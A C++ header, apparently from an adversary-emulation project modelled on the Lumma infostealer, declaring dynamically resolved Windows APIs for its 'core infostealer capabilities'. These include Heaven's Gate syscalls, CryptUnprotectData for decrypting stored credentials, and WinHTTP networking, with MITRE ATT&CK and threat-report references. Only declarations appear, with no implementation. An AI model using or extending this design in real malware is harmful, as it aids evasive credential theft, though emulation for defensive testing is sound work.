/*
 * This file defines functionality for dynamically resolving required API functions
 */

#pragma once

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif

#include <Windows.h>
#include <stdio.h>
#include <bcrypt.h>
#include <winhttp.h>
#include <wincrypt.h>
#include <gatekeeper/gatekeeper.hpp>
#include <gatekeeper/hash.hpp>

#define FILE_USE_FILE_POINTER_POSITION 0xfffffffe

#define FAIL_GET_NTDLL 0x50000
#define FAIL_GET_KERNEL32 0x50001
#define FAIL_LOAD_USER32 0x50002
#define FAIL_LOAD_BCRYPT 0x50005
#define FAIL_LOAD_WINHTTP 0x50006
#define FAIL_LOAD_CRYPT32 0x50007
#define FAIL_GET_LOADLIBRARYW 0x50010

#define FAIL_HEAP_ALLOCATION 0x50030

#define FAIL_GET_GETLASTERROR 0x51001
#define FAIL_GET_ZWCREATEFILE 0x51002
#define FAIL_GET_ZwClose 0x51003
#define FAIL_GET_SNPRINTF 0x51004
#define FAIL_GET_VSNPRINTF 0x51005
#define FAIL_GET_GETSYSTEMTIME 0x51006
#define FAIL_GET_HEAPALLOC 0x5101C
#define FAIL_GET_HEAPCREATE 0x5101E
#define FAIL_GET_HEAPDESTROY 0x5101F
#define FAIL_GET_HEAPFREE 0x51020
#define FAIL_GET_ZWWRITEFILE 0x51021
#define FAIL_GET_BCRYPTGENRANDOM 0x51022
#define FAIL_GET_GETCURSORPOS 0x51023
#define FAIL_GET_ZwDelayExecution 0x51024
#define FAIL_GET_EXPANDENVIRONMENTSTRINGSW 0x51025
#define FAIL_GET_ZwReadFile 0x5102C
#define FAIL_GET_ZwAllocateVirtualMemory 0x5102D
#define FAIL_GET_ZwFreeVirtualMemory 0x5102E
#define FAIL_GET_ZWDELETEFILE 0x5102F
#define FAIL_GET_LOCALFREE 0x51032

#define FAIL_GET_ZwQueryInformationFile 0x51100
#define FAIL_GET_ZwSetInformationFile 0x51101
#define FAIL_GET_RtlNtStatusToDosError 0x51102
#define FAIL_GET_RtlGetCurrentDirectory_U 0x51104
#define FAIL_GET_ZwQueryDirectoryFile 0x51105
#define FAIL_GET_ZwQuerySystemTime 0x51106
#define FAIL_GET_FileTimeToDosDateTime 0x51107
#define FAIL_GET_ZwFlushBuffersFile 0x51108

#define FAIL_GET_WINHTTPOPEN 0x52001
#define FAIL_GET_WINHTTPCONNECT 0x52002
#define FAIL_GET_WINHTTPOPENREQUEST 0x52003
#define FAIL_GET_WINHTTPADDREQUESTHEADERS 0x52004
#define FAIL_GET_WINHTTPSENDREQUEST 0x52005
#define FAIL_GET_WINHTTPRECEIVERESPONSE 0x52006
#define FAIL_GET_WINHTTPCLOSEHANDLE 0x52007
#define FAIL_GET_WINHTTPQUERYDATAAVAILABLE 0x52008
#define FAIL_GET_WINHTTPREADDATA 0x52009
#define FAIL_GET_WINHTTPQUERYHEADERS 0x5200A
#define FAIL_GET_WINHTTPQUERYOPTION 0x5200B
#define FAIL_GET_WINHTTPSETOPTION 0x5200C

#define FAIL_GET_CRYPTUNPROTECTDATA 0x52100
#define FAIL_GET_CRYPTSTRINGTOBINARYA 0x52101

using GetLastError_t = decltype(&GetLastError);
using vsnprintf_t = decltype(&_vsnprintf);
using snprintf_t = decltype(&_snprintf);
using GetSystemTime_t = decltype(&GetSystemTime);
using HeapAlloc_t = decltype(&HeapAlloc);
using HeapCreate_t = decltype(&HeapCreate);
using HeapDestroy_t = decltype(&HeapDestroy);
using HeapFree_t = decltype(&HeapFree);
using BCryptGenRandom_t = decltype(&BCryptGenRandom);
using LoadLibraryW_t = decltype(&LoadLibraryW);
using GetCursorPos_t = decltype(&GetCursorPos);
using ExpandEnvironmentStringsW_t = decltype(&ExpandEnvironmentStringsW);
using LocalFree_t = decltype(&LocalFree);
using FileTimeToDosDateTime_t = decltype(&FileTimeToDosDateTime);

using WinHttpOpen_t = decltype(&WinHttpOpen);
using WinHttpConnect_t = decltype(&WinHttpConnect);
using WinHttpOpenRequest_t = decltype(&WinHttpOpenRequest);
using WinHttpAddRequestHeaders_t = decltype(&WinHttpAddRequestHeaders);
using WinHttpSendRequest_t = decltype(&WinHttpSendRequest);
using WinHttpReceiveResponse_t = decltype(&WinHttpReceiveResponse);
using WinHttpCloseHandle_t = decltype(&WinHttpCloseHandle);
using WinHttpQueryDataAvailable_t = decltype(&WinHttpQueryDataAvailable);
using WinHttpReadData_t = decltype(&WinHttpReadData);
using WinHttpQueryHeaders_t = decltype(&WinHttpQueryHeaders);
using WinHttpQueryOption_t = decltype(&WinHttpQueryOption);
using WinHttpSetOption_t = decltype(&WinHttpSetOption);

using CryptUnprotectData_t = decltype(&CryptUnprotectData);
using CryptStringToBinaryA_t = decltype(&CryptStringToBinaryA);

extern gatekeeper::ssn_table g_ssn_table;

typedef ULONG (__stdcall *RtlNtStatusToDosError_t)(
    NTSTATUS Status
);

// https://processhacker.sourceforge.io/doc/ntrtl_8h.html
typedef ULONG (__stdcall *RtlGetCurrentDirectory_U_t)(
    ULONG BufferLength,
    PWSTR Buffer
);

struct func_pointers {
    HMODULE h_ntdll;
    HMODULE h_kernel32;
    HMODULE h_user32;
    HMODULE h_bcrypt;
    HMODULE h_winhttp;
    LoadLibraryW_t fp_LoadLibraryW;
    GetLastError_t fp_GetLastError;
    gatekeeper::syscall fp_ZwCreateFile;
    gatekeeper::syscall fp_ZwClose;
    gatekeeper::syscall fp_ZwFlushBuffersFile;
    gatekeeper::syscall fp_ZwQueryInformationFile;
    gatekeeper::syscall fp_ZwSetInformationFile;
    RtlNtStatusToDosError_t fp_RtlNtStatusToDosError;
    vsnprintf_t fp_vsnprintf;
    snprintf_t fp_snprintf;
    GetSystemTime_t fp_GetSystemTime;
    HeapAlloc_t fp_HeapAlloc;
    HeapCreate_t fp_HeapCreate;
    HeapDestroy_t fp_HeapDestroy;
    HeapFree_t fp_HeapFree;
    gatekeeper::syscall fp_ZwWriteFile;
    BCryptGenRandom_t fp_BCryptGenRandom;
    GetCursorPos_t fp_GetCursorPos;
    gatekeeper::syscall fp_ZwDelayExecution;
    RtlGetCurrentDirectory_U_t fp_RtlGetCurrentDirectory_U;
    ExpandEnvironmentStringsW_t fp_ExpandEnvironmentStringsW;
    gatekeeper::syscall fp_ZwQueryDirectoryFile;
    gatekeeper::syscall fp_ZwReadFile;
    gatekeeper::syscall fp_ZwAllocateVirtualMemory;
    gatekeeper::syscall fp_ZwFreeVirtualMemory;
    gatekeeper::syscall fp_ZwDeleteFile;
    gatekeeper::syscall fp_ZwQuerySystemTime;
    FileTimeToDosDateTime_t fp_FileTimeToDosDateTime;
    LocalFree_t fp_LocalFree;
    WinHttpOpen_t fp_WinHttpOpen;
    WinHttpConnect_t fp_WinHttpConnect;
    WinHttpOpenRequest_t fp_WinHttpOpenRequest;
    WinHttpAddRequestHeaders_t fp_WinHttpAddRequestHeaders;
    WinHttpSendRequest_t fp_WinHttpSendRequest;
    WinHttpReceiveResponse_t fp_WinHttpReceiveResponse;
    WinHttpCloseHandle_t fp_WinHttpCloseHandle;
    WinHttpQueryDataAvailable_t fp_WinHttpQueryDataAvailable;
    WinHttpReadData_t fp_WinHttpReadData;
    WinHttpQueryHeaders_t fp_WinHttpQueryHeaders;
    WinHttpQueryOption_t fp_WinHttpQueryOption;
    WinHttpSetOption_t fp_WinHttpSetOption;

    /* Crypt-related*/
    HMODULE h_crypt32;
    CryptUnprotectData_t fp_CryptUnprotectData;
    CryptStringToBinaryA_t fp_CryptStringToBinaryA;
};

/*
 * FetchFunctions:
 *      About:
 *          Dynamically resolves functions used in core infostealer capabilities.
 *          Nt/Zw functions are resolved using the SSN table for Heaven's Gate.
 *          Modules other than kernel32 and ntdll are loaded using LoadLibraryW,
 *          and functions not used in Heaven's Gate are dynamically resolved using
 *          the GetExportFromModule helper function.
 *      Result:
 *          ERROR_SUCCESS on success, otherwise error code.
 *      MITRE ATT&CK Techniques:
 *          T1027.007: Obfuscated Files or Information: Dynamic API Resolution
 *      CTI:
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 */
DWORD FetchFunctions(func_pointers* fp);